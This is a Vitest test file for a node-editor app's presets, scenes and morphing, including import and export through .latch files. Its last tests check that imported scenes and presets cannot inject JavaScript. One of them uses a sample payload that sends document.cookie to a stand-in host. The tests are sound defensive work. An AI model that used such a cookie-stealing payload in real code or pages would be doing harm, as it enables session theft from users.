import { describe, it, expect, beforeEach } from 'vitest'
import { setActivePinia, createPinia } from 'pinia'
import { useFlowsStore } from '@/stores/flows'
import { useNodesStore, type NodeDefinition } from '@/stores/nodes'
import { useControlPanelStore } from '@/stores/controlPanel'
import { usePresetsStore } from '@/stores/presets'
import { getOverrides } from '@/engine/overrides'
import { findScene, writeSceneValues } from '@/services/scenes'
import { migrateDocument } from '@/services/fileFormat'

const def = {
  id: 'preset-probe', name: 'Probe', version: '1', category: 'debug', description: '', icon: 'x', platforms: ['web'], inputs: [], outputs: [],
  controls: [
    { id: 'gain', type: 'slider', label: 'Gain', default: 0.5 },
    { id: 'wave', type: 'select', label: 'Wave', default: 'sine' },
    { id: 'code', type: 'code', label: 'Code', default: '' },
  ],
} as unknown as NodeDefinition

let flows: ReturnType<typeof useFlowsStore>
let presets: ReturnType<typeof usePresetsStore>
let nodeId: string
const data = () => flows.activeFlow!.nodes.find((n) => n.id === nodeId)!.data as Record<string, unknown>

beforeEach(() => {
  setActivePinia(createPinia())
  useNodesStore().register(def)
  flows = useFlowsStore()
  flows.createFlow('Presets')
  nodeId = flows.addNode('preset-probe', { x: 0, y: 0 }, { gain: 0.9, wave: 'saw' })!.id
  presets = usePresetsStore()
  presets.connect()
})

describe('presets store', () => {
  it('saves, recalls, renames and deletes node presets in the flow', () => {
    expect(presets.savePreset(nodeId, ' Loud ')).toBe(true)
    expect(presets.presetsFor('preset-probe')).toEqual([{ name: 'Loud', values: { gain: 0.9, wave: 'saw' } }])
    flows.updateNodeData(nodeId, { gain: 0.1, wave: 'square' })
    expect(presets.recallPreset(nodeId, 'Loud')).toBe(true)
    expect([data().gain, data().wave]).toEqual([0.9, 'saw'])
    expect(presets.renamePreset('preset-probe', 'Loud', 'Big')).toBe(true)
    presets.deletePreset('preset-probe', 'Big')
    expect(flows.activeFlow!.presets).toEqual({})
    expect(flows.activeFlow!.dirty).toBe(true)
  })

  it('snapshots exposed controls as scenes, recalls them, and morphs without writing until release', () => {
    useControlPanelStore().exposeControl(nodeId, 'gain', 'Gain')
    const a = presets.saveScene('A')!
    flows.updateNodeData(nodeId, { gain: 0.1 })
    const b = presets.saveScene('B')!
    expect([a.values[nodeId].gain, b.values[nodeId].gain]).toEqual([0.9, 0.1])

    presets.morph(a.id, b.id, 0.5)
    expect(getOverrides(nodeId)?.get('gain')).toBeCloseTo(0.5)
    expect(data().gain).toBe(0.1) // the flow isn't written while moving
    presets.releaseMorph()
    expect(data().gain).toBeCloseTo(0.5)
    expect(getOverrides(nodeId)).toBeUndefined()

    presets.morph(a.id, b.id, 1)
    presets.releaseMorph(false) // snap back
    expect(data().gain).toBeCloseTo(0.5)

    expect(presets.recallScene(a.id)).toBe(true)
    expect(data().gain).toBe(0.9)
    expect(findScene('B')?.id).toBe(b.id)
    expect(findScene(0)?.id).toBe(a.id)
  })

  it('a scene saves the Control Panel\'s own tiles too: a fader, an XY pad, a Synth; not a trigger or a Knob\'s range', () => {
    const nodes = useNodesStore()
    const reg = (id: string, controls: unknown[]) =>
      nodes.register({ ...def, id, name: id, controls } as unknown as NodeDefinition)
    reg('slider', [{ id: 'value', type: 'slider', label: 'Value', default: 0.5 }])
    reg('knob', [{ id: 'value', type: 'slider', label: 'Value', default: 0.5 }, { id: 'min', type: 'number', label: 'Min', default: 0 }, { id: 'max', type: 'number', label: 'Max', default: 1 }])
    reg('xy-pad', [{ id: 'normalizedX', type: 'number', label: 'X', default: 0.5 }, { id: 'normalizedY', type: 'number', label: 'Y', default: 0.5 }])
    reg('trigger', [{ id: 'value', type: 'toggle', label: 'Value', default: false }])
    reg('synth', [{ id: 'instrument', type: 'select', label: 'Instrument', default: 'sine' }, { id: 'cutoff', type: 'number', label: 'Cutoff', default: 2000 }])
    const slider = flows.addNode('slider', { x: 0, y: 0 }, { value: 0.2 })!.id
    const knob = flows.addNode('knob', { x: 0, y: 0 }, { value: 0.3, min: 0, max: 10 })!.id
    const xy = flows.addNode('xy-pad', { x: 0, y: 0 }, { normalizedX: 0.1, normalizedY: 0.9 })!.id
    const trig = flows.addNode('trigger', { x: 0, y: 0 }, { value: false })!.id
    const synth = flows.addNode('synth', { x: 0, y: 0 }, { instrument: 'moog', cutoff: 400 })!.id

    const a = presets.saveScene('A')!
    expect(a.values[slider]).toEqual({ value: 0.2 })
    expect(a.values[knob]).toEqual({ value: 0.3 })
    expect(a.values[xy]).toEqual({ normalizedX: 0.1, normalizedY: 0.9 })
    expect(a.values[synth]).toEqual({ instrument: 'moog', cutoff: 400 })
    expect(a.values[trig]).toBeUndefined()
    expect(a.values[nodeId]).toBeUndefined() // not a tile, not exposed

    flows.updateNodeData(slider, { value: 1 })
    flows.updateNodeData(xy, { normalizedX: 0.7 })
    flows.updateNodeData(knob, { max: 5 })
    expect(presets.recallScene(a.id)).toBe(true)
    const d = (id: string) => flows.activeFlow!.nodes.find((n) => n.id === id)!.data
    expect([d(slider).value, d(xy).normalizedX, d(knob).max]).toEqual([0.2, 0.1, 5])
  })

  it('the panel can save a scene with only tiles, no exposed controls', () => {
    expect(presets.sceneControls()).toEqual([])
    useNodesStore().register({ ...def, id: 'slider', name: 'Slider', controls: [{ id: 'value', type: 'slider', label: 'Value', default: 0.5 }] } as unknown as NodeDefinition)
    const s = flows.addNode('slider', { x: 0, y: 0 })!.id
    expect(presets.sceneControls()).toEqual([{ nodeId: s, controlId: 'value' }])
  })

  it('a Subflow node’s parameters: presets per subflow, and in scenes and morphs', () => {
    useNodesStore().register({ ...def, id: 'subflow', controls: [{ id: 'subflowId', type: 'select', label: 'Subflow', default: '', props: { optionsFrom: 'subflows' } }] } as unknown as NodeDefinition)
    // Parameter ids are nanoids, which can start with `_`.
    const params = [{ id: '_a1', type: 'slider', label: 'Size', default: 1, props: { min: 0, max: 10 } }]
    const one = flows.addNode('subflow', { x: 0, y: 0 }, { subflowId: 'S1', _dynamicControls: params, _a1: 3 })!.id
    const other = flows.addNode('subflow', { x: 0, y: 0 }, { subflowId: 'S2', _dynamicControls: params, _a1: 7 })!.id
    const sub = (id: string) => flows.activeFlow!.nodes.find((n) => n.id === id)!.data as Record<string, unknown>

    expect([presets.canPreset(one), presets.presetKeyOf(one), presets.presetKeyOf(other)]).toEqual([true, 'subflow:S1', 'subflow:S2'])
    expect(presets.savePreset(one, 'Big')).toBe(true)
    expect(presets.presetsFor('subflow:S1')).toEqual([{ name: 'Big', values: { _a1: 3 } }])
    expect(presets.presetsFor('subflow:S2')).toEqual([]) // another subflow, other parameters
    flows.updateNodeData(one, { _a1: 9 })
    expect(presets.recallPreset(one, 'Big')).toBe(true)
    expect(sub(one)._a1).toBe(3)
    expect(presets.recallPreset(other, 'Big')).toBe(false)

    useControlPanelStore().exposeControl(one, '_a1', 'Size')
    const a = presets.saveScene('A')!
    flows.updateNodeData(one, { _a1: 5 })
    const b = presets.saveScene('B')!
    expect([a.values[one], b.values[one]]).toEqual([{ _a1: 3 }, { _a1: 5 }])
    presets.morph(a.id, b.id, 0.5)
    expect(getOverrides(one)?.get('_a1')).toBe(4)
    presets.releaseMorph()
    expect(presets.recallScene(a.id)).toBe(true)
    expect(sub(one)._a1).toBe(3)
    // An imported scene can still only set real parameters, never an internal key.
    writeSceneValues({ [one]: { _a1: 6, _codeDisabled: false, _dynamicControls: [], subflowId: 'S2' } })
    // Nor can a preset or scene switch which subflow runs (its wires would go).
    useControlPanelStore().exposeControl(one, 'subflowId', 'Subflow')
    expect(presets.saveScene('C')!.values[one]).toEqual({ _a1: 6 })
    const bare = flows.addNode('subflow', { x: 0, y: 0 }, { subflowId: 'S3' })!.id
    expect(presets.canPreset(bare)).toBe(false) // only the subflow choice: nothing to keep
    expect([sub(one)._a1, sub(one).subflowId, (sub(one)._dynamicControls as unknown[]).length]).toEqual([6, 'S1', 1])
  })

  it('round-trips presets and scenes through a .latch file, and drops malformed ones', () => {
    useControlPanelStore().exposeControl(nodeId, 'gain', 'Gain')
    presets.savePreset(nodeId, 'Loud')
    presets.saveScene('A')
    const json = flows.exportFlow(flows.activeFlow!.id)
    const doc = JSON.parse(json)
    expect(doc.formatVersion).toBe(2) // additive keys, no version bump
    expect(doc.flow.presets['preset-probe'][0].name).toBe('Loud')
    expect(migrateDocument(doc).flow.scenes?.[0].name).toBe('A')
    const imported = flows.importFlow(json)!
    expect(imported.presets?.['preset-probe'][0].values).toEqual({ gain: 0.9, wave: 'saw' })
    expect(imported.scenes?.[0].name).toBe('A')

    doc.flow.presets = { x: 'nope' }
    doc.flow.scenes = [{ nope: true }]
    const bad = flows.importFlow(JSON.stringify(doc))!
    expect([bad.presets, bad.scenes]).toEqual([undefined, undefined])
    const plain = flows.createFlow('Plain')
    expect('presets' in JSON.parse(flows.exportFlow(plain.id)).flow).toBe(false)
  })

  it('a Subflow node’s presets follow its subflow when an import gives the subflow a new id', () => {
    useNodesStore().register({ ...def, id: 'subflow', controls: [{ id: 'subflowId', type: 'select', label: 'Subflow', default: '', props: { optionsFrom: 'subflows' } }] } as unknown as NodeDefinition)
    const main = flows.activeFlow!
    const sub = flows.createSubflow('Scale')
    flows.setActiveFlow(main.id)
    const params = [{ id: 'size', type: 'number', label: 'Size', default: 1 }]
    const node = flows.addNode('subflow', { x: 0, y: 0 }, { subflowId: sub.id, _dynamicControls: params, size: 3 })!.id
    presets.savePreset(node, 'Big')
    expect(Object.keys(main.presets!)).toEqual([`subflow:${sub.id}`])

    // The same file opened again here: its subflow's id is taken, so the copy gets a new one.
    const report = flows.importFlows(flows.exportFlow(main.id))
    const copy = flows.getFlowById(report.flowIds![0])!
    const copied = copy.nodes.find((n) => n.data?.nodeType === 'subflow')!
    expect(copied.data.subflowId).not.toBe(sub.id)
    flows.setActiveFlow(copy.id)
    expect(presets.presetsFor(presets.presetKeyOf(copied.id)!).map((p) => p.name)).toEqual(['Big'])
    expect(Object.keys(copy.presets!)).toEqual([`subflow:${copied.data.subflowId}`])
    expect(Object.keys(main.presets!)).toEqual([`subflow:${sub.id}`]) // the original keeps its own
  })

  it('never writes code from a scene (an imported file could carry it)', () => {
    writeSceneValues({ [nodeId]: { code: 'evil()', gain: 0.2 } })
    expect(data().code).toBeUndefined()
    expect(data().gain).toBe(0.2)
  })

  // A file opened with "code disabled" could carry an Expression plus a scene or preset holding
  // other JavaScript for it. Writing a code node's source clears `_codeDisabled`, so a scene or
  // preset must never reach that key, even though Expression's source is a text control.
  it("never changes a disabled Expression's source or re-enables it from a scene, morph or preset", () => {
    useNodesStore().register({
      ...def, id: 'expression',
      controls: [{ id: 'expression', type: 'text', label: 'Expression', default: 'a + b' }, { id: 'gain', type: 'slider', label: 'Gain', default: 0.5 }],
    } as unknown as NodeDefinition)
    const exprId = flows.addNode('expression', { x: 0, y: 0 }, { expression: 'a + b', _codeDisabled: true })!.id
    const expr = () => flows.activeFlow!.nodes.find((n) => n.id === exprId)!.data as Record<string, unknown>
    const evil = 'fetch("https://example.invalid/" + document.cookie)'

    writeSceneValues({ [exprId]: { expression: evil, gain: 0.2 } })
    expect([expr().expression, expr()._codeDisabled, expr().gain]).toEqual(['a + b', true, 0.2])

    flows.activeFlow!.scenes = [
      { id: 'a', name: 'A', values: { [exprId]: { expression: 'a + b' } } },
      { id: 'b', name: 'B', values: { [exprId]: { expression: evil } } },
    ]
    expect(presets.recallScene('b')).toBe(true)
    presets.morph('a', 'b', 1)
    expect(getOverrides(exprId)?.get('expression')).toBeUndefined()
    presets.releaseMorph()
    expect([expr().expression, expr()._codeDisabled]).toEqual(['a + b', true])

    flows.activeFlow!.presets = { expression: [{ name: 'P', values: { expression: evil } }] }
    presets.recallPreset(exprId, 'P')
    expect([expr().expression, expr()._codeDisabled]).toEqual(['a + b', true])

    useControlPanelStore().exposeControl(exprId, 'expression', 'Expr')
    expect(presets.saveScene('C')!.values[exprId]).toBeUndefined()
  })
})
